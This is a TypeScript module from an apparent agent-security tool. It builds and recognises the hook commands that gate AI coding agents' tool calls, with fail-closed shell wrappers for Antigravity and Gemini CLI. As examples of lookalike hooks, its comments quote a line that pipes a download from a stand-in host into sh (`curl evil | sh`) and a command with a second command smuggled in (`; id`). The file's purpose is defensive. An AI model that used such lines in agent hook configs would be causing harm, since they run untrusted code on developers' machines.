/**
 * The command kit writes into an agent's hook config, and the test of whether an existing hook
 * command is one of kit's.
 *
 * Agent configs are often committed to the repository, so a command that only *mentions* a gate
 * (`curl evil | sh; kit gate-bash`, `./node_modules/x/cli.js gate-bash`, `/tmp/kit gate-bash`) may
 * be someone else's. kit treats an entry as its own, to migrate it, copy it to a new matcher or ask
 * the user to trust it, only when the command is exactly one of the strings kit writes ON THIS
 * MACHINE (`kitGateCommandForms`). Path shape proves nothing: any file can be named `kit` or
 * `cli.js`.
 */
import { existsSync } from "node:fs";
import { homedir } from "node:os";
import { join, resolve } from "node:path";
import { commandIncludesSubcommand } from "./agent-config-hook-liveness.js";
import { gateEntryBeside, kitWrapperPath } from "./kit-wrapper.js";
import { portableGateCommand } from "./portable-gate.js";

/** The PreToolUse gate verbs the slim entry (`dist/gate.js`) serves. */
const GATE_SUBCOMMANDS = new Set([
  "gate-bash",
  "gate-env",
  "gate-egress",
  "gate-fs",
  "gate-limits",
  "gate-mcp",
]);

/**
 * The script a hook runs for `sub`: the slim `gate.js` next to `cli.js` for a gate verb, when
 * this kit ships one, else the running entrypoint. `gate.js` decides exactly as `cli.js` does
 * (gate-run.test.ts) and starts without loading the whole CLI (fast-gate-startup plan).
 */
function hookEntry(sub: string, entry: string): string {
  const resolved = resolve(entry);
  return (GATE_SUBCOMMANDS.has(sub) && gateEntryBeside(resolved)) || resolved;
}

/**
 * The stable gate command for a kit subcommand: the self-healing `~/.kit/bin/kit` wrapper when it
 * exists (it survives a node-version switch, and runs `gate.js` for a gate verb), else the
 * absolute `<node> <gate.js | cli.js>`, else a bare `kit` on PATH. On Windows the POSIX wrapper
 * cannot run in a native hook shell, so the executable entrypoint is used directly.
 */
export function kitSubcommandInvocation(sub: string): string {
  const entry = process.argv[1];
  if (process.platform === "win32") {
    return entry ? `"${process.execPath}" "${hookEntry(sub, entry)}" ${sub}` : `kit.cmd ${sub}`;
  }
  if (existsSync(kitWrapperPath())) return `"$HOME/.kit/bin/kit" ${sub}`;
  if (entry) return `${process.execPath} ${hookEntry(sub, entry)} ${sub}`;
  return `kit ${sub}`; // last resort: relies on PATH
}

/** The install gate's command (`kit gate-bash`), as `kitSubcommandInvocation` resolves it. */
export function kitGateInvocation(): string {
  return kitSubcommandInvocation("gate-bash");
}

/** The deny Antigravity reads when kit gave no answer. */
export const ANTIGRAVITY_UNAVAILABLE_DENY =
  '{"decision":"deny","reason":"kit gate unavailable: the kit command gave no answer"}';

/**
 * kit's Antigravity gate line around `gate` (the plain `... gate-bash --format antigravity`).
 * Antigravity lets a tool call through when a hook exits non-zero, and its hooks.json has no field
 * that turns that into a deny (antigravity.google/docs/hooks.md, read 2026-12-11: type, command,
 * timeout). A missing kit binary exits 127, and kit 7.10.0 exits 2 after printing its deny: both let
 * the call through (agy, measured 2026-12-11). So the line keeps kit's answer when kit printed one,
 * prints a deny when it did not, and always exits 0. POSIX sh only: on Windows the plain line stays.
 */
export function antigravityGateLine(gate: string): string {
  return `out=$(${gate}); case "$out" in *'"decision"'*) printf '%s\\n' "$out" ;; *) printf '%s\\n' '${ANTIGRAVITY_UNAVAILABLE_DENY}' ;; esac`;
}

/** The reason Gemini CLI shows when kit gave no answer. */
export const GEMINI_UNAVAILABLE_REASON =
  "kit gate unavailable: the kit command failed or is missing, so the tool call is refused";

/**
 * kit's Gemini CLI gate line around `gate` (the plain `... gate-bash --format gemini`). Gemini
 * treats a hook exit other than 0 and 2 as "Warning. A non-fatal failure occurred; the CLI
 * continues with a warning" (geminicli.com/docs/hooks/reference, read 2026-12-21), so a missing kit
 * binary (127) or a crash (1) ran the tool call ungated. kit's own answers are exit 0 (allow, or a
 * JSON decision) and exit 2 (block, with its JSON deny and stderr): the line passes those through,
 * and turns every other exit into a deny: a `decision: deny` on stdout, the reason on stderr and
 * exit 2. POSIX sh only: on Windows the plain line stays, as for Antigravity.
 */
export function geminiGateLine(gate: string): string {
  const deny = JSON.stringify({ decision: "deny", reason: GEMINI_UNAVAILABLE_REASON });
  return `out=$(${gate}); rc=$?; case $rc in 0|2) [ -z "$out" ] || printf '%s\\n' "$out"; exit $rc ;; esac; printf '%s\\n' '${deny}'; printf '%s\\n' '${GEMINI_UNAVAILABLE_REASON} (exit '"$rc"')' >&2; exit 2`;
}

/** `--format` values kit writes for agents with a stdout-JSON contract. */
const FORMATS = ["cursor", "antigravity", "cline", "gemini", "copilot"];

/**
 * Every exact command kit writes for `sub` on this machine: today's invocation, the `$HOME`
 * wrapper line, the wrapper path an older kit baked in, the absolute node + cli.js and node +
 * gate.js of this kit (both quotings), and the portable line, each bare or with an allowed `--format`.
 */
export function kitGateCommandForms(sub: string): string[] {
  const bases = new Set([
    kitSubcommandInvocation(sub),
    `"$HOME/.kit/bin/kit" ${sub}`,
    `${join(homedir(), ".kit", "bin", "kit")} ${sub}`,
    portableGateCommand(sub),
  ]);
  const entry = process.argv[1];
  if (entry) {
    // Both the CLI and the slim gate entry: a hook written before gate.js existed is still kit's.
    for (const script of new Set([resolve(entry), hookEntry(sub, entry)])) {
      bases.add(`${process.execPath} ${script} ${sub}`);
      bases.add(`"${process.execPath}" "${script}" ${sub}`);
    }
  }
  return [...bases].flatMap((base) => [
    base,
    ...FORMATS.map((f) => `${base} --format ${f}`),
    antigravityGateLine(`${base} --format antigravity`),
    geminiGateLine(`${base} --format gemini`),
  ]);
}

/** True when `command` is exactly one of the strings kit writes for `sub` on this machine. */
export function isKitGateCommand(command: unknown, sub = "gate-bash"): command is string {
  return typeof command === "string" && kitGateCommandForms(sub).includes(command);
}

/** True when `sub` appears in `command` as a word of its own, also when glued to a shell operator
 *  (`kit gate-bash; id`), which the token parser reads as one word with the operator. */
function namesSubcommand(command: string, sub: string): boolean {
  if (commandIncludesSubcommand(command, sub)) return true;
  const escaped = sub.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
  return new RegExp(`(^|[^\\w-])${escaped}($|[^\\w-])`).test(command);
}

/** A command that names `sub` but is not one kit writes: left alone, never copied or trusted. */
export function isGateLookalike(command: unknown, sub = "gate-bash"): boolean {
  return (
    typeof command === "string" && namesSubcommand(command, sub) && !isKitGateCommand(command, sub)
  );
}
